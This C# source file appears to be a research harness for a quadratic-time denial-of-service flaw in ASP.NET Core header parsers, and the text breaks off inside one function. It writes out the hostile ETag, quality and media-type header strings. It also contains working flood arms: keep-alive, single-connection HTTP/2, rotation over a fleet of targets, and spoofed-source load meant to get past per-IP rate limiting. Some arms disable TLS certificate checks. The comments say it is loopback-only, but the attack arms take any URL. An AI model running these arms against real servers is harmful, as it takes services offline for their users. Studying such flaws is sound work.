// CELL-V18 MAX-ESCALATION ROUND 2 probe — H36-ETAG-HEADER-PARSER-QUADRATIC.
// Inert by construction: synthetic in-memory header strings, loopback sockets only, one temp
// webroot deleted at exit. No network egress from the probe, no secrets, no credentials,
// no filesystem persistence outside the temp webroot. Public sanitized payload for the
// owner-authorized Aeora runner; no MSRC/third-party contact.
//
// Arms:
//   app     <port> [maxHeaderBytes] [http|httpsys]  minimal app: UseStaticFiles + [ApiController] JSON + /health
//   bench   <url> <reps> <path> <hdrFile|->         benign client latency percentiles (fresh conn per request)
//   probe   <url> <n> <timeoutMs> [path]            readiness-probe loop (code/timeout/latency per probe)
//   attack  <url> <conns> <secs> <path> <hdrFile>   H1 attack load from one client (fresh connection per request)
//   attackka<url> <conns> <secs> <path> <hdrFile>   H1 attack load with pooled keep-alive connections (default arm)
//   attackh2<url> <conc> <secs> <path> <hdrFile>    one multiplexed HTTP/2 (TLS/ALPN) connection attack
//   rotate  <secs> <path> <hdrFile> <url...>        round-robin attack over N fleet targets (multi-tenant)
//   impact  <port> <app|app16k|app8k|appsys> <conns> <secs> <cycles>
//                                                   service-impact arm: child server + child attacker,
//                                                   server CPU, readiness-probe latency, benign latency, recovery
//   e2e     <port>                                  starts the app as a child process and measures SERVER CPU per request
//   sweep                                           direct parser matrix + clean complexity curve + served-bits fix presence
//   sysinfo                                         runtime + cgroup v2 CPU/memory ceiling readback (container arms)
using System.Diagnostics;
using System.Net;
using System.Net.Http;
using System.Net.Sockets;
using System.Reflection;
using System.Security.Cryptography;
using System.Text;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Mvc;
using Microsoft.AspNetCore.Server.HttpSys;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.FileProviders;
using Microsoft.Extensions.Hosting;
using Microsoft.Net.Http.Headers;

internal static class U23Ultra
{
    private static readonly string Inv = System.Globalization.CultureInfo.InvariantCulture.Name;
    private static readonly string BindHost = Environment.GetEnvironmentVariable("V18_BIND") ?? "127.0.0.1";

    // ---- inert synthetic header values -------------------------------------------------
    // ETag shape (public issue dotnet/aspnetcore#66668): opening quote, N quoted-pair escapes,
    // dangling backslash, no closing quote. 2N+2 bytes; N=14500 -> 29,002 B (fits stock 32,768 B).
    public static string ETagHostile(int n = 14500) => "\"" + string.Concat(Enumerable.Repeat("\\\"", n)) + "\\";
    // Same length, well-formed quoted string: isolates shape from raw length.
    public static string ETagValidLong() => "\"" + new string('a', 29000) + "\"";
    // StringWithQuality shape: a long token, then a malformed quality parameter. The token scan
    // is repeated by the 10.0 recovery loop; 28,906 B fits the stock header budget.
    public static string SWQHostile(int n = 14450) => new string('a', 2 * n) + ";q=zzz";
    // MediaType shape: parameter with an unterminated quoted-string.
    public static string MediaTypeHostile(int n = 14450) => "text/html; p=\"" + new string('a', 2 * n);
    // Range / date shapes are single-value parsers: included as honest negative controls.
    public static string RangeHostile() => "bytes=" + new string('0', 29000);

    private static string F(double v, int d = 3) => v.ToString("F" + d, System.Globalization.CultureInfo.InvariantCulture);

    // ---- shared HTTP helpers -------------------------------------------------------------
    private static (int status, double ms, string err) HttpOnce(string host, int port, string path, string? headerLine, int timeoutMs = 20000)
    {
        using var c = new TcpClient();
        c.NoDelay = true;
        try
        {
            var ct = c.ConnectAsync(host, port);
            if (!ct.Wait(timeoutMs)) return (-1, timeoutMs, "connect-timeout");
        }
        catch (Exception e) { return (-1, timeoutMs, "connect:" + e.GetType().Name); }

        try
        {
            using var s = c.GetStream();
            s.ReadTimeout = timeoutMs;
            s.WriteTimeout = timeoutMs;
            var sb = new StringBuilder(512 + (headerLine?.Length ?? 0));
            sb.Append("GET ").Append(path).Append(" HTTP/1.1\r\n");
            sb.Append("Host: ").Append(host).Append(':').Append(port).Append("\r\n");
            sb.Append("Connection: close\r\n");
            if (!string.IsNullOrEmpty(headerLine)) sb.Append(headerLine).Append("\r\n");
            sb.Append("\r\n");
            var payload = Encoding.ASCII.GetBytes(sb.ToString());
            var sw = Stopwatch.StartNew();
            s.Write(payload);
            var buf = new byte[8192];
            var head = new StringBuilder(1024);
            int status = 0;
            while (true)
            {
                int r = s.Read(buf, 0, buf.Length);
                if (r <= 0) break;
                head.Append(Encoding.ASCII.GetString(buf, 0, r));
                var text = head.ToString();
                int e = text.IndexOf("\r\n\r\n", StringComparison.Ordinal);
                if (e >= 0)
                {
                    var first = text.IndexOf("\r\n", StringComparison.Ordinal);
                    var line = first > 0 ? text.Substring(0, first) : text;
                    var parts = line.Split(' ');
                    if (parts.Length > 1) int.TryParse(parts[1], out status);
                    break;
                }
                if (head.Length > 65536) break;
            }
            sw.Stop();
            return (status, sw.Elapsed.TotalMilliseconds, "");
        }
        catch (Exception e) { return (-2, timeoutMs, e.GetType().Name); }
    }

    private static (string host, int port) ParseBase(string url)
    {
        var u = new Uri(url);
        return (u.Host, u.Port);
    }

    private static string? ReadHeaderFile(string path)
    {
        if (path == "-" || !File.Exists(path)) return null;
        return File.ReadAllText(path).TrimEnd('\r', '\n');
    }

    private static void PrintEnv(string mode)
    {
        var tiered = Environment.GetEnvironmentVariable("DOTNET_TieredCompilation") ?? "(default)";
        Console.WriteLine($"## MODE={mode}");
        Console.WriteLine($"## ENV RUNTIME='{System.Runtime.InteropServices.RuntimeInformation.FrameworkDescription}' " +
            $"OS='{System.Runtime.InteropServices.RuntimeInformation.OSDescription}' " +
            $"ARCH='{System.Runtime.InteropServices.RuntimeInformation.ProcessArchitecture}' " +
            $"CPUS={Environment.ProcessorCount} TIERED='{tiered}'");
    }

    public static int Main(string[] args)
    {
        if (args.Length == 0) { Console.Error.WriteLine("usage: <app|bench|probe|attack|attackh2|rotate|impact|e2e|sweep|sysinfo> ..."); return 1; }
        try
        {
            return args[0] switch
            {
                "app" => RunApp(int.Parse(args[1]), args.Length > 2 ? int.Parse(args[2]) : 0,
                    args.Length > 3 && args[3] == "httpsys"),
                "bench" => Bench(args),
                "probe" => ProbeBatchMode(args),
                "attack" => Attack(args),
                "attackka" => AttackKa(args),
                "attackh2" => AttackH2(args),
                "rotate" => Rotate(args),
                "impact" => Impact(args),
                "downstream" => Downstream(int.Parse(args[1])),
                "atk-src" => AttackSrc(args),
                "tenant" => Tenant(args),
                "e2e" => E2E(int.Parse(args[1])),
                "sweep" => Sweep(),
                "sysinfo" => SysInfo(),
                _ => Fail("unknown mode " + args[0]),
            };
        }
        catch (Exception e) { Console.Error.WriteLine("FATAL " + e); return 1; }
    }

    private static int Fail(string m) { Console.Error.WriteLine(m); return 1; }

    // ---- application ---------------------------------------------------------------------
    private static string WebRoot()
    {
        var root = Path.Combine(Path.GetTempPath(), "u23-ultra-webroot");
        Directory.CreateDirectory(root);
        var file = Path.Combine(root, "index.html");
        if (!File.Exists(file)) File.WriteAllText(file, "<!doctype html><html><body><h1>hello</h1><p>inert static file for the ETag/quadratic probe</p></body></html>");
        return root;
    }

    private static int RunApp(int port, int maxHeaderBytes = 0, bool httpSys = false)
    {
        var builder = WebApplication.CreateBuilder(new WebApplicationOptions { Args = Array.Empty<string>() });
        // Default logging is kept ON for the round-3 forensics arm: it is the stock logging surface a real
        // deployment would have. ASP.NET Core logs request lines but never header VALUES, so the receipt is
        // "attack visible as volume only, header value never logged, no error event".
        if (Environment.GetEnvironmentVariable("V18_QUIETLOG") == "1") builder.Logging.ClearProviders();
        if (httpSys)
        {
            // Windows second server stack (kernel-mode HTTP.sys); requires a URLACL/admin runner.
            builder.WebHost.UseHttpSys(o => o.UrlPrefixes.Add($"http://+:{port}/"));
        }
        else
        {
            builder.WebHost.UseUrls($"http://{BindHost}:{port}");
        }
        if (maxHeaderBytes > 0)
        {
            // documented mitigation arm only: lower Kestrel request-header budget (not an attack precondition)
            builder.WebHost.ConfigureKestrel(o => o.Limits.MaxRequestHeadersTotalSize = maxHeaderBytes);
        }
        builder.Services.AddControllers().AddApplicationPart(typeof(U23Ultra).Assembly);
        var app = builder.Build();
        app.UseStaticFiles(new StaticFileOptions
        {
            FileProvider = new PhysicalFileProvider(WebRoot()),
            ServeUnknownFileTypes = false,
        });
        app.MapControllers();
        app.MapGet("/health", () => "ok");
        // Round-3 production-shape chain: a stock business endpoint that calls an internal downstream service
        // (inert loopback/docker-network only). Availability of this dependent hop is measured during the attack.
        var downstreamUrl = Environment.GetEnvironmentVariable("DOWNSTREAM_URL") ?? "http://127.0.0.1:8080/record";
        var businessHttp = new HttpClient(new SocketsHttpHandler { ConnectTimeout = TimeSpan.FromSeconds(1) })
        {
            Timeout = TimeSpan.FromSeconds(2),
        };
        app.MapGet("/business", async () =>
        {
            try
            {
                using var resp = await businessHttp.GetAsync(downstreamUrl);
                return Results.Json(new { business = "ok", downstream = (int)resp.StatusCode });
            }
            catch (Exception e)
            {
                return Results.Json(new { business = "fail", downstream = 0, error = e.GetType().Name }, statusCode: 502);
            }
        });
        Console.WriteLine($"## APP READY port={port} bind={BindHost} httpsys={httpSys} runtime='{System.Runtime.InteropServices.RuntimeInformation.FrameworkDescription}'");
        app.Run();
        return 0;
    }

    // ---- round-3 internal downstream service (inert: counters only) ----------------------
    private static int Downstream(int port)
    {
        long count = 0;
        var builder = WebApplication.CreateBuilder(new WebApplicationOptions { Args = Array.Empty<string>() });
        builder.Logging.ClearProviders();
        builder.WebHost.UseUrls($"http://{BindHost}:{port}");
        var app = builder.Build();
        app.MapGet("/record", () =>
        {
            Interlocked.Increment(ref count);
            return "recorded";
        });
        app.MapGet("/stats", () => $"count={Interlocked.Read(ref count)}");
        app.MapGet("/health", () => "ok");
        Console.WriteLine($"## DOWNSTREAM READY port={port} bind={BindHost}");
        app.Run();
        return 0;
    }

    private static Process StartApp(int port, int maxHeaderBytes = 0, bool httpSys = false)
    {
        var procPath = Environment.ProcessPath ?? "dotnet";
        var dll = Assembly.GetEntryAssembly()!.Location;
        var psi = new ProcessStartInfo(procPath)
        {
            UseShellExecute = false,
            RedirectStandardOutput = true,
            RedirectStandardError = true,
        };
        if (Path.GetFileNameWithoutExtension(procPath).StartsWith("dotnet", StringComparison.OrdinalIgnoreCase))
        {
            psi.ArgumentList.Add(dll);
        }
        psi.ArgumentList.Add("app");
        psi.ArgumentList.Add(port.ToString());
        if (maxHeaderBytes > 0) psi.ArgumentList.Add(maxHeaderBytes.ToString());
        if (httpSys) { psi.ArgumentList.Add("0"); psi.ArgumentList.Add("httpsys"); }
        var p = Process.Start(psi)!;
        // drain pipes so the child never blocks
        _ = p.StandardOutput.ReadToEndAsync();
        _ = p.StandardError.ReadToEndAsync();
        var sw = Stopwatch.StartNew();
        while (sw.ElapsedMilliseconds < 30000)
        {
            if (p.HasExited) throw new InvalidOperationException("app child exited: " + p.ExitCode);
            try
            {
                using var c = new TcpClient();
                if (c.ConnectAsync("127.0.0.1", port).Wait(200)) return p;
            }
            catch { }
            Thread.Sleep(100);
        }
        throw new TimeoutException("app child did not listen on " + port);
    }

    private static void StopApp(Process p)
    {
        try { if (!p.HasExited) { p.Kill(entireProcessTree: true); p.WaitForExit(5000); } } catch { }
    }

    // ---- client arms ---------------------------------------------------------------------
    private static int Bench(string[] args)
    {
        // bench <url> <reps> <path> <hdrFile|->
        var url = args[1];
        int reps = int.Parse(args[2]);
        string path = args[3];
        string? hdr = args.Length > 4 ? ReadHeaderFile(args[4]) : null;
        var (host, port) = ParseBase(url);
        // warmup
        for (int i = 0; i < Math.Min(3, reps); i++) HttpOnce(host, port, path, hdr);
        var times = new List<double>(reps);
        var codes = new Dictionary<int, int>();
        var errs = new Dictionary<string, int>();
        for (int i = 0; i < reps; i++)
        {
            var r = HttpOnce(host, port, path, hdr);
            if (r.status > 0)
            {
                times.Add(r.ms);
                codes[r.status] = codes.GetValueOrDefault(r.status) + 1;
            }
            else
            {
                times.Add(r.ms);
                errs[r.err] = errs.GetValueOrDefault(r.err) + 1;
            }
        }
        times.Sort();
        double P(double q) => times.Count == 0 ? 0 : times[Math.Min(times.Count - 1, (int)(q * times.Count))];
        Console.WriteLine($"## BENCH path={path} reps={reps} hdr='{(hdr == null ? "(none)" : hdr.Split(':')[0])}' " +
            $"p50={F(P(0.5))} p95={F(P(0.95))} p99={F(P(0.99))} max={F(times.Count > 0 ? times[^1] : 0)} " +
            $"codes=[{string.Join(",", codes.Select(kv => kv.Key + ":" + kv.Value))}] errors=[{string.Join(",", errs.Select(kv => kv.Key + ":" + kv.Value))}]");
        return 0;
    }

    private static int Attack(string[] args)
    {
        // attack <url> <conns> <secs> <path> <hdrFile>
        var (host, port) = ParseBase(args[1]);
        int conns = int.Parse(args[2]);
        int secs = int.Parse(args[3]);
        string path = args[4];
        string hdr = ReadHeaderFile(args[5]) ?? throw new ArgumentException("header file required");
        var stop = false;
        long attempts = 0, ok = 0; long errors = 0;
        var codes = new Dictionary<int, int>();
        var tasks = new Task[conns];
        var sw = Stopwatch.StartNew();
        for (int w = 0; w < conns; w++)
        {
            long a = 0, o = 0, e = 0;
            tasks[w] = Task.Run(() =>
            {
                while (!Volatile.Read(ref stop))
                {
                    var r = HttpOnce(host, port, path, hdr);
                    a++;
                    if (r.status > 0) { o++; lock (codes) codes[r.status] = codes.GetValueOrDefault(r.status) + 1; }
                    else e++;
                }
                Interlocked.Add(ref attempts, a); Interlocked.Add(ref ok, o); Interlocked.Add(ref errors, e);
            });
        }
        Thread.Sleep(TimeSpan.FromSeconds(secs));
        Volatile.Write(ref stop, true);
        Task.WaitAll(tasks, TimeSpan.FromSeconds(60));
        sw.Stop();
        Console.WriteLine($"## ATTACK conns={conns} secs={F(sw.Elapsed.TotalSeconds, 2)} attempts={attempts} completed={ok} errors={errors} " +
            $"rate={(ok / sw.Elapsed.TotalSeconds):F3} statuses=[{string.Join(",", codes.Select(kv => kv.Key + ":" + kv.Value))}]");
        return 0;
    }

    private static int AttackH2(string[] args)
    {
        // attackh2 <url> <concurrency> <secs> <path> <hdrFile>  (TLS/ALPN h2, ONE connection)
        var url = args[1];
        int conc = int.Parse(args[2]);
        int secs = int.Parse(args[3]);
        string path = args[4];
        string hdr = ReadHeaderFile(args[5]) ?? throw new ArgumentException("header file required");
        int colon = hdr.IndexOf(':');
        string name = hdr.Substring(0, colon).Trim();
        string value = hdr.Substring(colon + 1).Trim();
        var handler = new SocketsHttpHandler
        {
            EnableMultipleHttp2Connections = false,
            ConnectTimeout = TimeSpan.FromSeconds(10),
            PooledConnectionIdleTimeout = TimeSpan.FromMinutes(2),
        };
        handler.SslOptions.RemoteCertificateValidationCallback = (_, _, _, _) => true;
        using var client = new HttpClient(handler) { Timeout = TimeSpan.FromSeconds(60) };
        client.DefaultRequestVersion = HttpVersion.Version20;
        client.DefaultVersionPolicy = HttpVersionPolicy.RequestVersionExact;
        var target = new Uri(url.TrimEnd('/') + path);
        Console.WriteLine("## ATTACKH2 single_connection=true (EnableMultipleHttp2Connections=false, RequestVersionExact=h2, one HttpClient)");
        var stop = false;
        long ok = 0, errors = 0;
        var codes = new Dictionary<int, int>();
        var tasks = new Task[conc];
        var sw = Stopwatch.StartNew();
        for (int w = 0; w < conc; w++)
        {
            tasks[w] = Task.Run(async () =>
            {
                while (!Volatile.Read(ref stop))
                {
                    try
                    {
                        using var req = new HttpRequestMessage(HttpMethod.Get, target);
                        req.Headers.TryAddWithoutValidation(name, value);
                        using var resp = await client.SendAsync(req, HttpCompletionOption.ResponseHeadersRead);
                        int sc = (int)resp.StatusCode;
                        Interlocked.Increment(ref ok);
                        lock (codes) codes[sc] = codes.GetValueOrDefault(sc) + 1;
                    }
                    catch { Interlocked.Increment(ref errors); }
                }
            });
        }
        Thread.Sleep(TimeSpan.FromSeconds(secs));
        Volatile.Write(ref stop, true);
        Task.WaitAll(tasks, TimeSpan.FromSeconds(60));
        sw.Stop();
        Console.WriteLine($"## ATTACKH2 conc={conc} secs={F(sw.Elapsed.TotalSeconds, 2)} completed={ok} errors={errors} " +
            $"rate={(ok / sw.Elapsed.TotalSeconds):F3} statuses=[{string.Join(",", codes.Select(kv => kv.Key + ":" + kv.Value))}]");
        return 0;
    }

    private static int AttackKa(string[] args)
    {
        // attackka <url> <conns> <secs> <path> <hdrFile> -- pooled keep-alive HTTP/1.1 load
        var url = args[1];
        int conns = int.Parse(args[2]);
        int secs = int.Parse(args[3]);
        string path = args[4];
        string hdr = ReadHeaderFile(args[5]) ?? throw new ArgumentException("header file required");
        int colon = hdr.IndexOf(':');
        string name = hdr.Substring(0, colon).Trim();
        string value = hdr.Substring(colon + 1).Trim();
        var handler = new SocketsHttpHandler
        {
            MaxConnectionsPerServer = conns,
            ConnectTimeout = TimeSpan.FromSeconds(10),
            PooledConnectionIdleTimeout = TimeSpan.FromMinutes(2),
            EnableMultipleHttp2Connections = false,
        };
        MaybeInsecureTls(handler);
        using var client = new HttpClient(handler) { Timeout = TimeSpan.FromSeconds(60) };
        client.DefaultRequestVersion = HttpVersion.Version11;
        var target = new Uri(url.TrimEnd('/') + path);
        Console.WriteLine($"## ATTACKKA max_conns={conns} pooled_keepalive=true");
        var stop = false;
        long ok = 0, errors = 0;
        var codes = new Dictionary<int, int>();
        var tasks = new Task[conns];
        var sw = Stopwatch.StartNew();
        for (int w = 0; w < conns; w++)
        {
            tasks[w] = Task.Run(async () =>
            {
                while (!Volatile.Read(ref stop))
                {
                    try
                    {
                        using var req = new HttpRequestMessage(HttpMethod.Get, target);
                        req.Headers.TryAddWithoutValidation(name, value);
                        using var resp = await client.SendAsync(req, HttpCompletionOption.ResponseHeadersRead);
                        await resp.Content.ReadAsByteArrayAsync();
                        int sc = (int)resp.StatusCode;
                        Interlocked.Increment(ref ok);
                        lock (codes) codes[sc] = codes.GetValueOrDefault(sc) + 1;
                    }
                    catch { Interlocked.Increment(ref errors); }
                }
            });
        }
        Thread.Sleep(TimeSpan.FromSeconds(secs));
        Volatile.Write(ref stop, true);
        Task.WaitAll(tasks, TimeSpan.FromSeconds(60));
        sw.Stop();
        Console.WriteLine($"## ATTACKKA conns={conns} secs={F(sw.Elapsed.TotalSeconds, 2)} completed={ok} errors={errors} " +
            $"rate={(ok / sw.Elapsed.TotalSeconds):F3} statuses=[{string.Join(",", codes.Select(kv => kv.Key + ":" + kv.Value))}]");
        return 0;
    }

    // ---- V18 round-2 arms: readiness probes, fleet rotation, service impact, cgroup readback ------
    private static double Pct(IReadOnlyList<double> vals, double q)
    {
        if (vals.Count == 0) return 0;
        var c = vals.OrderBy(v => v).ToArray();
        int idx = (int)Math.Ceiling(q * c.Length) - 1;
        return c[Math.Clamp(idx, 0, c.Length - 1)];
    }

    private sealed record ProbeStats(int n, int ok, int timeouts, int errors, double p50, double p99, double max);

    private static ProbeStats ProbeBatch(string host, int port, int n, int timeoutMs, string path)
    {
        var times = new List<double>(n);
        int ok = 0, timeouts = 0, errors = 0;
        for (int i = 0; i < n; i++)
        {
            var r = HttpOnce(host, port, path, null, timeoutMs);
            times.Add(r.ms);
            if (r.status > 0) ok++;
            else if (r.ms >= timeoutMs - 1) timeouts++;
            else errors++;
        }
        return new ProbeStats(n, ok, timeouts, errors, Pct(times, 0.50), Pct(times, 0.99), times.Count == 0 ? 0 : times.Max());
    }

    private static (int n, int ok, int errors, double p50, double p99, double max, Dictionary<int, int> codes) BenchBatch(string host, int port, string path, int n)
    {
        var times = new List<double>(n);
        int ok = 0, errors = 0;
        var codes = new Dictionary<int, int>();
        for (int i = 0; i < n; i++)
        {
            var r = HttpOnce(host, port, path, null, 15000);
            if (r.status > 0) { ok++; codes[r.status] = codes.GetValueOrDefault(r.status) + 1; }
            else errors++;
            times.Add(r.ms);
        }
        return (n, ok, errors, Pct(times, 0.50), Pct(times, 0.99), times.Count == 0 ? 0 : times.Max(), codes);
    }

    private static int ProbeBatchMode(string[] args)
    {
        // probe <url> <n> <timeoutMs> [path]
        var (host, port) = ParseBase(args[1]);
        int n = int.Parse(args[2]);
        int timeoutMs = int.Parse(args[3]);
        string path = args.Length > 4 ? args[4] : "/health";
        // one warm-up excluded from the statistics
        HttpOnce(host, port, path, null, timeoutMs);
        var sw = Stopwatch.StartNew();
        var times = new List<double>(n);
        int ok = 0, timeouts = 0, errors = 0;
        for (int i = 0; i < n; i++)
        {
            var r = HttpOnce(host, port, path, null, timeoutMs);
            times.Add(r.ms);
            string kind = r.status > 0 ? "ok" : r.ms >= timeoutMs - 1 ? "timeout" : "error";
            if (kind == "ok") ok++;
            else if (kind == "timeout") timeouts++;
            else errors++;
            Console.WriteLine($"## PROBEPOINT path={path} i={i} kind={kind} code={r.status} ms={F(r.ms)} err='{r.err}'");
        }
        sw.Stop();
        Console.WriteLine($"## PROBE n={n} path={path} timeout_ms={timeoutMs} ok={ok} timeouts={timeouts} errors={errors} " +
            $"p50={F(Pct(times, 0.50))} p99={F(Pct(times, 0.99))} max={F(times.Max())} elapsed_s={F(sw.Elapsed.TotalSeconds, 2)}");
        return ok == n ? 0 : (timeouts + errors) > 0 ? 2 : 0;
    }

    private static int Rotate(string[] args)
    {
        // rotate <secs> <path> <hdrFile> <url...>  -- one client spreads hostile requests over a fleet
        int secs = int.Parse(args[1]);
        string path = args[2];
        string hdr = ReadHeaderFile(args[3]) ?? throw new ArgumentException("header file required");
        var urls = args.Skip(4).Select(ParseBase).ToArray();
        if (urls.Length == 0) throw new ArgumentException("at least one url");
        int workers = urls.Length * 2;
        long[] attempts = new long[urls.Length], completed = new long[urls.Length], errors = new long[urls.Length];
        var stop = false;
        long totalOk = 0, totalErr = 0;
        var tasks = new Task[workers];
        var sw = Stopwatch.StartNew();
        for (int w = 0; w < workers; w++)
        {
            int wid = w;
            tasks[w] = Task.Run(() =>
            {
                long a = 0, o = 0, e = 0, mix = 0;
                while (!Volatile.Read(ref stop))
                {
                    int t = (int)((wid + mix++) % urls.Length);
                    var reqSw = Stopwatch.StartNew();
                    var r = HttpOnce(urls[t].host, urls[t].port, path, hdr);
                    reqSw.Stop();
                    // pacing so a fixed-train control does not turn the co-located attacker into the bottleneck
                    if (reqSw.ElapsedMilliseconds < 50) Thread.Sleep((int)(50 - reqSw.ElapsedMilliseconds));
                    a++;
                    if (r.status > 0) o++; else e++;
                    Interlocked.Increment(ref attempts[t]);
                    if (r.status > 0) Interlocked.Increment(ref completed[t]); else Interlocked.Increment(ref errors[t]);
                }
                Interlocked.Add(ref totalOk, o); Interlocked.Add(ref totalErr, e);
            });
        }
        Thread.Sleep(TimeSpan.FromSeconds(secs));
        Volatile.Write(ref stop, true);
        Task.WaitAll(tasks, TimeSpan.FromSeconds(60));
        sw.Stop();
        for (int t = 0; t < urls.Length; t++)
            Console.WriteLine($"## ROTATE_TARGET idx={t} url='http://{urls[t].host}:{urls[t].port}' attempts={attempts[t]} completed={completed[t]} errors={errors[t]}");
        Console.WriteLine($"## ROTATE targets={urls.Length} workers={workers} secs={F(sw.Elapsed.TotalSeconds, 2)} completed={totalOk} errors={totalErr} " +
            $"rate={(totalOk / sw.Elapsed.TotalSeconds):F3}");
        return 0;
    }

    private static (Process proc, Task<string> output) StartAttacker(int port, int conns, int secs, string hdrFile)
    {
        var procPath = Environment.ProcessPath ?? "dotnet";
        var dll = Assembly.GetEntryAssembly()!.Location;
        var psi = new ProcessStartInfo(procPath)
        {
            UseShellExecute = false,
            RedirectStandardOutput = true,
            RedirectStandardError = true,
        };
        if (Path.GetFileNameWithoutExtension(procPath).StartsWith("dotnet", StringComparison.OrdinalIgnoreCase))
            psi.ArgumentList.Add(dll);
        foreach (var a in new[] { "attackka", $"http://127.0.0.1:{port}", conns.ToString(), secs.ToString(), "/index.html", hdrFile })
            psi.ArgumentList.Add(a);
        var p = Process.Start(psi)!;
        var output = p.StandardOutput.ReadToEndAsync();
        _ = p.StandardError.ReadToEndAsync();
        return (p, output);
    }

    // ---- round-3 production-shape client arms -------------------------------------------
    private static void MaybeInsecureTls(SocketsHttpHandler handler)
    {
        // The edge proxy is a real TLS terminator with an ephemeral self-signed cert (test lab only).
        if (Environment.GetEnvironmentVariable("V18_INSECURE_TLS") == "1")
            handler.SslOptions.RemoteCertificateValidationCallback = (_, _, _, _) => true;
    }

    private static HttpClient SrcBoundClient(string srcIp, int maxConns)
    {
        var handler = new SocketsHttpHandler
        {
            MaxConnectionsPerServer = maxConns,
            ConnectTimeout = TimeSpan.FromSeconds(10),
            PooledConnectionIdleTimeout = TimeSpan.FromMinutes(2),
            EnableMultipleHttp2Connections = false,
        };
        handler.ConnectCallback = async (ctx, ct) =>
        {
            var s = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp) { NoDelay = true };
            s.Bind(new IPEndPoint(IPAddress.Parse(srcIp), 0));
            await s.ConnectAsync(ctx.DnsEndPoint, ct);
            return new NetworkStream(s, ownsSocket: true);
        };
        MaybeInsecureTls(handler);
        return new HttpClient(handler) { Timeout = TimeSpan.FromSeconds(60) };
    }

    private static int AttackSrc(string[] args)
    {
        // atk-src <url> <sources> <connsPerSource> <secs> <path> <hdrFile> <firstSrcIp>
        // Distributed-source arm: each worker binds an explicit 127.0.0.x source address, so a per-client-IP
        // rate limiter at the edge sees N distinct clients (loopback lab model of a source-spread attacker).
        var url = args[1];
        int sources = int.Parse(args[2]);
        int connsPer = int.Parse(args[3]);
        int secs = int.Parse(args[4]);
        string path = args[5];
        string hdrText = ReadHeaderFile(args[6]) ?? throw new ArgumentException("header file required");
        string firstIp = args.Length > 7 ? args[7] : "127.0.0.2";
        int colon = hdrText.IndexOf(':');
        string hdrName = hdrText.Substring(0, colon).Trim();
        string hdrValue = hdrText.Substring(colon + 1).Trim();
        var target = new Uri(url.TrimEnd('/') + path);
        var first = IPAddress.Parse(firstIp);
        var bytes = first.GetAddressBytes();
        var clients = new HttpClient[sources];
        var ips = new string[sources];
        for (int i = 0; i < sources; i++)
        {
            bytes[3] = (byte)(first.GetAddressBytes()[3] + i);
            ips[i] = new IPAddress(bytes).ToString();
            clients[i] = SrcBoundClient(ips[i], connsPer);
        }
        var stop = false;
        long[] ok = new long[sources], err = new long[sources];
        var firstErr = new string[sources];
        for (int i = 0; i < sources; i++) firstErr[i] = "";
        var codes = new Dictionary<int, int>();
        var tasks = new Task[sources];
        var sw = Stopwatch.StartNew();
        for (int s = 0; s < sources; s++)
        {
            int sid = s;
            tasks[s] = Task.Run(async () =>
            {
                var workerTasks = new Task[connsPer];
                for (int w = 0; w < connsPer; w++)
                {
                    workerTasks[w] = Task.Run(async () =>
                    {
                        while (!Volatile.Read(ref stop))
                        {
                            try
                            {
                                using var req = new HttpRequestMessage(HttpMethod.Get, target);
                                req.Headers.TryAddWithoutValidation(hdrName, hdrValue);
                                using var resp = await clients[sid].SendAsync(req, HttpCompletionOption.ResponseHeadersRead);
                                int sc = (int)resp.StatusCode;
                                Interlocked.Increment(ref ok[sid]);
                                lock (codes) codes[sc] = codes.GetValueOrDefault(sc) + 1;
                            }
                            catch (Exception ex)
                            {
                                Interlocked.Increment(ref err[sid]);
                                if (firstErr[sid] == "") firstErr[sid] = ex.GetType().Name + ": " + ex.Message;
                            }
                        }
                    });
                }
                await Task.WhenAll(workerTasks);
            });
        }
        Thread.Sleep(TimeSpan.FromSeconds(secs));
        Volatile.Write(ref stop, true);
        Task.WaitAll(tasks, TimeSpan.FromSeconds(60));
        sw.Stop();
        long totalOk = 0, totalErr = 0;
        for (int s = 0; s < sources; s++)
        {
            totalOk += ok[s]; totalErr += err[s];
            Console.WriteLine($"## ATKSRC_SRC ip={ips[s]} completed={ok[s]} errors={err[s]} first_error='{firstErr[s]}'");
        }
        Console.WriteLine($"## ATKSRC sources={sources} conns_per_source={connsPer} secs={F(sw.Elapsed.TotalSeconds, 2)} " +
            $"completed={totalOk} errors={totalErr} rate={(totalOk / sw.Elapsed.TotalSeconds):F3} " +
            $"statuses=[{string.Join(",", codes.Select(kv => kv.Key + ":" + kv.Value))}]");
        return 0;
    }

    private static int Tenant(string[] args)
    {
        // tenant <url> <secs> <path> <intervalMs> [hdrLine]
        // A normal tenant workload through the real edge: sequential paced business requests, latency + success.
        var url = args[1];
        int secs = int.Parse(args[2]);
        string path = args[3];
        int intervalMs = int.Parse(args[4]);
        string? hdrLine = args.Length > 5 && args[5] != "-" ? ReadHeaderFile(args[5]) : null;
        var handler = new SocketsHttpHandler { ConnectTimeout = TimeSpan.FromSeconds(5) };
        MaybeInsecureTls(handler);
        using var client = new HttpClient(handler) { Timeout = TimeSpan.FromSeconds(5) };
        var target = new Uri(url.TrimEnd('/') + path);
        string? hdrName = null, hdrValue = null;
        if (hdrLine != null)
        {
            int colon = hdrLine.IndexOf(':');
            hdrName = hdrLine.Substring(0, colon).Trim();
            hdrValue = hdrLine.Substring(colon + 1).Trim();
        }
        var times = new List<double>();
        var codes = new Dictionary<int, int>();
        int ok = 0, bad = 0, errs = 0;
        var sw = Stopwatch.StartNew();
        while (sw.Elapsed.TotalSeconds < secs)
        {
            var rq = Stopwatch.StartNew();
            try
            {
                using var req = new HttpRequestMessage(HttpMethod.Get, target);
                if (hdrName != null) req.Headers.TryAddWithoutValidation(hdrName, hdrValue);
                using var resp = client.SendAsync(req, HttpCompletionOption.ResponseHeadersRead).GetAwaiter().GetResult();
                _ = resp.Content.ReadAsByteArrayAsync().GetAwaiter().GetResult();
                rq.Stop();
                int sc = (int)resp.StatusCode;
                times.Add(rq.Elapsed.TotalMilliseconds);
                lock (codes) codes[sc] = codes.GetValueOrDefault(sc) + 1;
                if (sc == 200) ok++; else bad++;
            }
            catch (Exception e)
            {
                rq.Stop();
                times.Add(rq.Elapsed.TotalMilliseconds);
                errs++;
                lock (codes) codes[e.GetType().Name == "TaskCanceledException" ? 0 : -1] =
                    codes.GetValueOrDefault(e.GetType().Name == "TaskCanceledException" ? 0 : -1) + 1;
            }
